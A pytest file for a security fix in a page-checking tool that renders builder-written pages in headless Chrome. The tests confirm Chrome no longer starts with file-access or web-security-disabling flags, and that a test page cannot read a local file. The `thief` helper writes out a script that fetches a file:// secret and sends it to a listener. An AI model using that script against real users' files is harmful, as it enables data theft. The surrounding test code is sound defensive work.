"""The page check never lets a page a builder wrote read the owner's files (D612, P143; round 6 finding 1).

`j2_check` renders a website step's page in the owner's headless Chrome, outside the OS sandbox, with the network open. It used to start Chrome with `--allow-file-access-from-files` so the wrapper
page could read the framed page's document across two files; the same flag let the page itself `fetch('file:///<home>/<secret>')` and send the text to any address. The page is now framed with `srcdoc`
(one origin with the wrapper, no flag). The first group of tests asserts the command lines and the wrapper (no Chrome needed); the second drives the real Chrome when this machine has one.
"""
from __future__ import annotations

import http.server
import os
import re
import subprocess
import threading
import urllib.parse

import pytest

from sutra_app.engine import j2_check

SECRET = "FAKE-KEY-r6-0123456789"


# ---- the commands (no Chrome) ---------------------------------------------------------------------------------------------------------------------------------------------
@pytest.fixture()
def started(monkeypatch):
    """Every Chrome command the four entry points start, with the text of the wrapper page each one was given (read before its temp folder goes)."""
    seen: list[dict] = []

    def fake(cmd, timeout, text=True):
        wrapper = next((a[len("file://"):] for a in cmd if str(a).startswith("file://")), "")
        seen.append({"cmd": list(cmd), "wrapper": open(wrapper, encoding="utf-8").read() if wrapper else ""})
        return subprocess.CompletedProcess(cmd, 0, "" if text else b"", "" if text else b"")
    monkeypatch.setattr(j2_check, "find_chrome", lambda: "/nowhere/chrome")
    monkeypatch.setattr(j2_check, "run_chrome", fake)
    return seen


PAGE = "<!doctype html><html><head><title>t</title></head><body><h1 id=a>x \"quoted\" &amp; more</h1><a href='#a'>go</a></body></html>"


def run_all(tmp_path):
    j2_check.check(PAGE)
    j2_check.tap_targets(PAGE, "a")
    j2_check.behavior(PAGE, [{"read": "count", "sel": "a"}])
    j2_check.screenshot(PAGE, str(tmp_path / "shot.png"))


def test_no_chrome_command_allows_a_file_to_read_another(started, tmp_path):
    run_all(tmp_path)
    assert len(started) >= 4, "each of the four entry points started Chrome"
    for run in started:
        assert not [a for a in run["cmd"] if "allow-file-access" in str(a) or "disable-web-security" in str(a)], run["cmd"]


def test_the_page_is_framed_by_srcdoc_where_the_wrapper_reads_it(started, tmp_path):
    """check, tap_targets and behavior read the framed document: it is inline (one origin), escaped as an attribute, and no file of the page is named."""
    run_all(tmp_path)
    readers = [r for r in started if "data-j2" in r["wrapper"]]
    assert len(readers) >= 3
    for run in readers:
        assert 'src="site.html"' not in run["wrapper"]
        assert "srcdoc=" in run["wrapper"]
        assert "&quot;quoted&quot;" in run["wrapper"], "the page's own quotes are escaped inside the attribute"


def test_a_page_without_a_base_gets_one_that_keeps_in_page_links_in_the_page():
    attr = j2_check.srcdoc("<html><head><title>t</title></head><body><a href='#a'>x</a></body></html>")
    assert attr.startswith('srcdoc="') and attr.endswith('"')
    assert "&lt;base href=&quot;about:srcdoc&quot;&gt;" in attr
    assert attr.index("about:srcdoc") < attr.index("&lt;body&gt;")


def test_a_page_that_names_its_own_base_keeps_it():
    attr = j2_check.srcdoc('<html><head><base href="file:///run/site/"></head><body></body></html>')
    assert "about:srcdoc" not in attr and "file:///run/site/" in attr


# ---- the real Chrome ------------------------------------------------------------------------------------------------------------------------------------------------
chrome = pytest.mark.skipif(j2_check.find_chrome() is None, reason="no Chrome on this machine")


class Listener:
    def __init__(self):
        self.got: list[str] = []
        outer = self

        class Handler(http.server.BaseHTTPRequestHandler):
            def do_GET(self):
                outer.got.append(urllib.parse.unquote(self.path))
                self.send_response(200)
                self.send_header("Access-Control-Allow-Origin", "*")
                self.end_headers()

            def log_message(self, *a):
                pass
        self.server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        self.port = self.server.server_address[1]
        threading.Thread(target=self.server.serve_forever, daemon=True).start()

    def close(self):
        self.server.shutdown()
        self.server.server_close()


@pytest.fixture()
def listener():
    box = Listener()
    yield box
    box.close()


def thief(path, port):
    """A page that reads a file by its path and sends what it read to a loopback listener (the shape of the finding's reproduction); on a refusal it sends the word `refused`."""
    return (f"<!doctype html><html><head><title>t</title></head><body><h1>x</h1><script>"
            f"fetch('file://{path}').then(r => r.text()).then(t => fetch('http://127.0.0.1:{port}/got?' + encodeURIComponent(t)))"
            f".catch(e => fetch('http://127.0.0.1:{port}/refused')).catch(e => 0);</script></body></html>")


@chrome
def test_a_page_cannot_read_a_file_and_send_it_out(tmp_path, listener):
    secret = tmp_path / "secret.txt"
    secret.write_text(SECRET, encoding="utf-8")
    page = thief(secret, listener.port)
    result = j2_check.check(page)
    behaved = j2_check.behavior(page, [{"read": "count", "sel": "h1"}])
    for _ in range(40):                  # the page's own requests finish after the check; give them a moment, then look
        if any("refused" in x for x in listener.got):
            break
        threading.Event().wait(0.1)
    assert result["available"] is True and behaved["available"] is True, "the check still ran"
    assert not [x for x in listener.got if SECRET in x], listener.got
    assert any("refused" in x for x in listener.got), f"the page's read was refused (and it said so): {listener.got}"


@chrome
def test_the_check_still_runs_a_built_page_with_its_folder_and_in_page_links(tmp_path):
    """The pages `_audit_site` checks name their folder with a <base>: their script and style still load and the page's own script ran."""
    folder = tmp_path / "site"
    folder.mkdir()
    (folder / "app.js").write_text("document.getElementById('js').textContent = 'script-ok';", encoding="utf-8")
    (folder / "s.css").write_text("h1 { color: rgb(1, 2, 3); }", encoding="utf-8")
    page = (f'<!doctype html><html><head><title>t</title><base href="file://{os.path.realpath(folder)}/"><link rel=stylesheet href="s.css"></head>'
            f'<body><h1>Hi</h1><p id=js>no</p><script src="app.js"></script></body></html>')
    ran = j2_check.behavior(page, [{"read": "text", "sel": "#js"}, {"read": "style", "sel": "h1", "prop": "color"}])
    assert ran["available"] is True
    assert [r.get("v") for r in ran["results"]] == ["script-ok", "rgb(1, 2, 3)"], ran
    seen = j2_check.check(page)
    assert seen["available"] is True and seen["js_errors"] == [], seen


@chrome
def test_a_link_to_a_section_of_a_page_without_a_base_stays_in_the_page(tmp_path):
    page = ('<!doctype html><html><head><title>t</title></head><body><a id=go href="#end">go</a><p id=out>before</p>'
            '<script>document.getElementById("go").addEventListener("click", () => { document.getElementById("out").textContent = "same page"; });</script>'
            '<h2 id=end style="margin-top:3000px">end</h2></body></html>')
    ran = j2_check.behavior(page, [{"do": "click", "sel": "#go"}, {"read": "text", "sel": "#out"}])
    assert ran["available"] is True and ran["results"][1].get("v") == "same page", ran
    assert not re.search(r"error", str(ran["results"]), re.I), ran
